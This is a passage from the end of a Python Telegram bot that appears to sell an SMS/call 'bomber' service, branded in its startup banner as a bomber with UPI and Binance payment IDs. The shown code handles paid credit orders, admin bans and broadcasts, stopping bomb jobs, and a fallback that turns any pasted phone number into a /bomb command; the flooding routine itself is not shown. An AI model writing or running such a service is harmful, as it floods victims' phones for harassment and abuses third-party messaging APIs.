        return alert(c, "⛔ admin only")
    _, act, oid = c.data.split(":")
    o = dbr("SELECT * FROM orders WHERE id=?", (oid,), one=True)
    if not o:
        return alert(c, "order nahi mila")
    if o["status"] != "pending" and act != "rf":
        return alert(c, f"already {o['status']}")
    if act == "ok":
        run("UPDATE orders SET status='approved' WHERE id=?", (oid,))
        add_credits(o["uid"], o["credits"], "order #" + oid)
        notify(o["uid"], f"✅ <b>{t('payment approved')}</b>\n🧾 #{oid} · {o['credits']} cr\n"
                         f"⚡ {t('balance')}: {(get_user(o['uid']) or {'credits': 0})['credits']}\n{t('bomb karo')}: /bomb")
        note = f"✅ approved by {name_of(c.from_user.id)}"
    elif act == "no":
        run("UPDATE orders SET status='rejected' WHERE id=?", (oid,))
        notify(o["uid"], f"❌ <b>{t('payment reject')}</b>\n🧾 #{oid}\n💬 {SUPPORT}")
        note = f"❌ rejected by {name_of(c.from_user.id)}"
    else:
        u = get_user(o["uid"])
        if not u or u["credits"] < o["credits"]:
            return alert(c, "user ke paas itne credits nahi")
        take_credits(o["uid"], o["credits"])
        run("UPDATE orders SET status='refunded' WHERE id=?", (oid,))
        notify(o["uid"], f"💸 <b>{t('refund')}</b> — {o['credits']} cr kaat liye\n🧾 #{oid}\n💬 {SUPPORT}")
        note = f"💸 refunded by {name_of(c.from_user.id)}"
    log(int(oid), act, str(o["uid"]))
    try:
        bot.edit_message_caption(head("ᴏʀᴅᴇʀ", note) + q(f"🧾 #{oid} · {o['plan']} · {o['credits']} cr\n🔑 {o['txn']}"),
                                 c.message.chat.id, c.message.message_id)
    except Exception:
        edit(c, head("ᴏʀᴅᴇʀ", note) + q(f"🧾 #{oid} · {o['credits']} cr"))
    ack(c, "done")

# ══════════════════════════════════════════════════════════════════
#  ADMIN PANEL
# ══════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["admin", "panel"])
def cmd_admin(m):
    ensure_user(m.from_user.id, m.from_user.first_name, m.from_user.username)
    if not is_admin(m.from_user.id):
        return send(m.chat.id, q(f"⛔ <b>{t('access denied')}</b>\n🆔 <code>{m.from_user.id}</code>\n"
                                 f"{t('owner se add karwao')} {OWNER_TAG}"))
    txt, mark = card_admin()
    send(m.chat.id, txt, mark)


@bot.message_handler(commands=["owner"])
def cmd_owner(m):
    uid = m.from_user.id
    if not is_owner(uid):
        return send(m.chat.id, q("👑 owner only"))
    p = (m.text or "").split()[1:]
    if not p:
        return send(m.chat.id, q("/owner add|del|list|ban|unban <uid> [reason]"))
    sub = p[0].lower()
    if sub == "list":
        ids = [r["uid"] for r in dbr("SELECT uid FROM admins")]
        return send(m.chat.id, q("👑 <b>admins</b>\n" + "\n".join(f"<code>{i}</code> {name_of(i)}" for i in ids)))
    if len(p) < 2 or not p[1].lstrip("-").isdigit():
        return send(m.chat.id, q("uid do"))
    tid = int(p[1])
    if sub == "add":
        run("INSERT OR IGNORE INTO admins(uid,added) VALUES(?,?)", (tid, NOW()))
        add_credits(tid, 25, "admin gift")
        notify(tid, f"🛡 <b>{t('aap admin ban gaye')}</b>\n/panel")
        send(m.chat.id, q(f"✅ {tid} admin"))
    elif sub == "del":
        run("DELETE FROM admins WHERE uid=?", (tid,))
        send(m.chat.id, q(f"✅ {tid} admin se hata"))
    elif sub in ("ban", "unban"):
        reason = " ".join(p[2:]) or "—"
        run("UPDATE users SET banned=?, ban_reason=? WHERE uid=?", (1 if sub == "ban" else 0, reason, tid))
        send(m.chat.id, q(f"{'🚫 banned' if sub == 'ban' else '✅ unbanned'} {tid}"))


@bot.message_handler(commands=["give"])
def cmd_give(m):
    if not is_admin(m.from_user.id):
        return send(m.chat.id, q("⛔ admin only"))
    p = (m.text or "").split()[1:]
    if len(p) < 2 or not p[0].isdigit() or not p[1].lstrip("-").isdigit():
        return send(m.chat.id, q("/give <uid> <credits>"))
    uid, n = int(p[0]), int(p[1])
    add_credits(uid, n, "admin " + name_of(m.from_user.id))
    notify(uid, f"⚡ <b>{'+' if n > 0 else ''}{n} credits</b> {t('admin se mile')}")
    send(m.chat.id, q(f"✅ {uid} → {n:+d} cr"))


def prompt(m, key, label, example):
    send(m.chat.id, q(f"{label}\n<i>{example}</i>\n\n/cancel"), kb([B("❌ ᴄᴀɴᴄᴇʟ", "adm:home", style="danger")]))
    bot.register_next_step_handler(m, adm_step, key)


def adm_step(m, key):
    if not m or not getattr(m, "from_user", None) or (m.text or "").startswith("/"):
        return
    if not is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    cid = m.chat.id
    try:
        if key in ("add", "deduct", "refund"):
            target, n = int(parts[0]), abs(int(parts[1])) if len(parts) > 1 else None
            if key == "deduct":
                n = -n
            if key == "refund":
                if not take_credits(target, n):
                    return send(cid, q("❌ user ke paas itne credits nahi"))
            else:
                add_credits(target, n, "admin " + name_of(m.from_user.id))
            notify(target, f"{'⚡' if n > 0 else '➖'} <b>{n:+d} credits</b> — {key}\n💬 {SUPPORT}")
            send(cid, q(f"✅ {key} · {target} · {n:+d} cr"))
        elif key in ("ban", "unban"):
            target = int(parts[0])
            reason = " ".join(parts[1:]) or "—"
            run("UPDATE users SET banned=?, ban_reason=? WHERE uid=?", (1 if key == "ban" else 0, reason, target))
            notify(target, f"{'🚫 banned' if key == 'ban' else '✅ unbanned'} {reason}")
            send(cid, q(f"✅ {key} {target}"))
        elif key == "find":
            txt, mark = card_user_admin(int(parts[0]))
            send(cid, txt, mark)
        elif key == "bcast":
            if not is_owner(m.from_user.id):
                return send(cid, q("👑 owner only"))
            users = dbr("SELECT uid FROM users")
            ok = 0
            for r in users:
                try:
                    bot.send_message(r["uid"], q(f"📢 <b>ʙʀᴏᴀᴅᴄᴀꜱᴛ</b>\n\n{m.text}"))
                    ok += 1
                    time.sleep(0.05)
                except Exception:
                    pass
            send(cid, q(f"📢 {ok}/{len(users)} {t('ko chala gaya')}"))
        elif key == "admins":
            if not is_owner(m.from_user.id):
                return send(cid, q("👑 owner only"))
            sub = parts[0]
            tid = int(parts[1])
            if sub == "add":
                run("INSERT OR IGNORE INTO admins(uid,added) VALUES(?,?)", (tid, NOW()))
                notify(tid, "🛡 <b>admin ban gaye</b>\n/panel")
                send(cid, q(f"✅ {tid} admin"))
            else:
                run("DELETE FROM admins WHERE uid=?", (tid,))
                send(cid, q(f"✅ {tid} removed"))
    except (ValueError, IndexError):
        send(cid, q("❌ format galat"))


@bot.callback_query_handler(func=lambda c: c.data.startswith("adm:"))
def cb_admin(c):
    if not is_admin(c.from_user.id):
        return alert(c, "⛔ admin only")
    act = c.data.split(":")[1]
    ack(c)
    uid = c.from_user.id
    if act == "home":
        txt, mark = card_admin()
        return edit(c, txt, mark)
    prompts = {"add": ("⚡ add credits — <code>uid credits</code>", "123456789 50"),
               "deduct": ("➖ deduct credits — <code>uid credits</code>", "123456789 25"),
               "refund": ("💸 refund — <code>uid credits</code>", "123456789 100"),
               "ban": ("🚫 ban — <code>uid reason</code>", "123456789 spam"),
               "unban": ("✅ unban — <code>uid</code>", "123456789"),
               "find": ("🔍 find — <code>uid</code>", "123456789"),
               "bcast": ("📢 broadcast — text bhejo", "Meri nayi offer..."),
               "admins": ("👑 <code>add uid</code> / <code>del uid</code>", "add 123456789")}
    if act in prompts:
        label, ex = prompts[act]
        return prompt(c.message, act, label, ex)
    if act == "pending":
        rows = dbr("SELECT * FROM orders WHERE status='pending' ORDER BY id DESC LIMIT 10")
        if not rows:
            return edit(c, head("ᴘᴇɴᴅɪɴɢ") + q(t("koi pending order nahi")), kb([B("◀ ᴀᴅᴍɪɴ", "adm:home")]))
        for o in rows:
            try:
                bot.send_photo(uid, o["shot"], caption=card_order_admin(o)[0], reply_markup=card_order_admin(o)[1],
                               parse_mode="HTML")
            except Exception:
                send(uid, *card_order_admin(o))
        edit(c, head("ᴘᴇɴᴅɪɴɢ", f"{len(rows)} orders") + q(t("neeche bhej diye")), kb([B("◀ ᴀᴅᴍɪɴ", "adm:home")]))
    elif act == "users":
        rows = dbr("SELECT uid,credits,hits,banned FROM users ORDER BY uid DESC LIMIT 15")
        body = "\n".join(f"{'🚫' if r['banned'] else '👤'} <code>{r['uid']}</code> · {r['credits']} cr · {r['hits']} hits"
                         for r in rows)
        edit(c, head("ʟᴀᴛᴇꜱᴛ ᴜꜱᴇʀꜱ") + q(body or "—"), kb([B("◀ ᴀᴅᴍɪɴ", "adm:home")]))
    elif act == "stats":
        s = stats()
        body = "\n".join(f"{t(k)}: <b>{num(v)}</b>" for k, v in s.items())
        edit(c, head("ꜱᴛᴀᴛꜱ") + q(body), kb([B("◀ ᴀᴅᴍɪɴ", "adm:home")]))
    elif act == "maint":
        new = "0" if maint_on() else "1"
        cfg_set("maint", new)
        edit(c, head("ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ", "ON" if new == "1" else "OFF") + q(
            "🛠 " + t("maintenance mode ab") + (" ON" if new == "1" else " OFF")), kb([B("◀ ᴀᴅᴍɪɴ", "adm:home")]))


@bot.callback_query_handler(func=lambda c: c.data.startswith("admq:"))
def cb_admin_quick(c):
    if not is_admin(c.from_user.id):
        return alert(c, "⛔ admin only")
    p = c.data.split(":")
    act, tid = p[1], int(p[2])
    ack(c)
    if act in ("add", "deduct", "refund"):
        n = int(p[3])
        if act == "deduct":
            n = -n
        if act == "refund" and not take_credits(tid, abs(n)):
            return alert(c, "user ke paas credits nahi")
        else:
            add_credits(tid, n, "admin " + name_of(c.from_user.id))
        notify(tid, f"{'⚡' if n > 0 else '➖'} <b>{n:+d} credits</b> ({act})")
    elif act in ("ban", "unban"):
        run("UPDATE users SET banned=?, ban_reason=? WHERE uid=?", (1 if act == "ban" else 0, "admin", tid))
        notify(tid, f"{'🚫 banned' if act == 'ban' else '✅ unbanned'}")
    txt, mark = card_user_admin(tid)
    edit(c, txt, mark)


@bot.callback_query_handler(func=lambda c: c.data.startswith("jobstop:"))
def cb_jobstop(c):
    j = JOBS.get(c.data.split(":")[1])
    ack(c)
    if not j:
        return alert(c, "job khatam")
    if j["uid"] != c.from_user.id and not is_admin(c.from_user.id):
        return alert(c, "ye job tumhari nahi")
    j["stop"] = True
    edit(c, q(f"🔴 {t('stop kar diya')} <code>{j['phone']}</code>"), kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))


@bot.callback_query_handler(func=lambda c: c.data.startswith("pay:"))
def cb_pay2(c):
    pass

# ══════════════════════════════════════════════════════════════════
#  FALLBACK
# ══════════════════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: True)
def fallback(m):
    if not m.text or m.text.startswith("/"):
        return
    uid = m.from_user.id
    ensure_user(uid, m.from_user.first_name, m.from_user.username)
    nums, _bad = parse_phones(m.text)
    if nums:
        m.text = "/bomb " + " ".join(nums)
        return cmd_bomb(m)
    send(m.chat.id, q(f"🤔 {t('samajh nahi aaya')}\n📱 /bomb 9876543210\n📖 /help"),
         kb([B("🏠 ᴍᴇɴᴜ", "home:back")]))

# ══════════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════════
def main():
    init_db()
    migrate()
    rand = random.choice
    print(f"""
╔══════════════════════════════════════════════════════════════╗
║   ⚡  ᴊ ᴇ x x ʏ   ɴ ᴏ ɪ ʀ   ʙ ᴏ ᴍ ʙ ᴇ ʀ   v 2 1 0          ║
║   ᴅᴇᴠ / ᴏᴡɴᴇʀ : {DEV:<46}=║
║   ᴀᴘɪꜱ : {len(APIS) if APIS else 0:<52}=║
║   ᴜᴘɪ : {UPI_ID:<22} ʙɪɴᴀɴᴄᴇ : {BINANCE_UID:<14}=║
╚══════════════════════════════════════════════════════════════╝""")
    for w in WARN:
        print("⚠️", w)
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=25)
        except KeyboardInterrupt:
            print("bye")
            break
        except Exception as e:
            print("poll crash:", e)
            time.sleep(3)


if __name__ == "__main__":
    main()
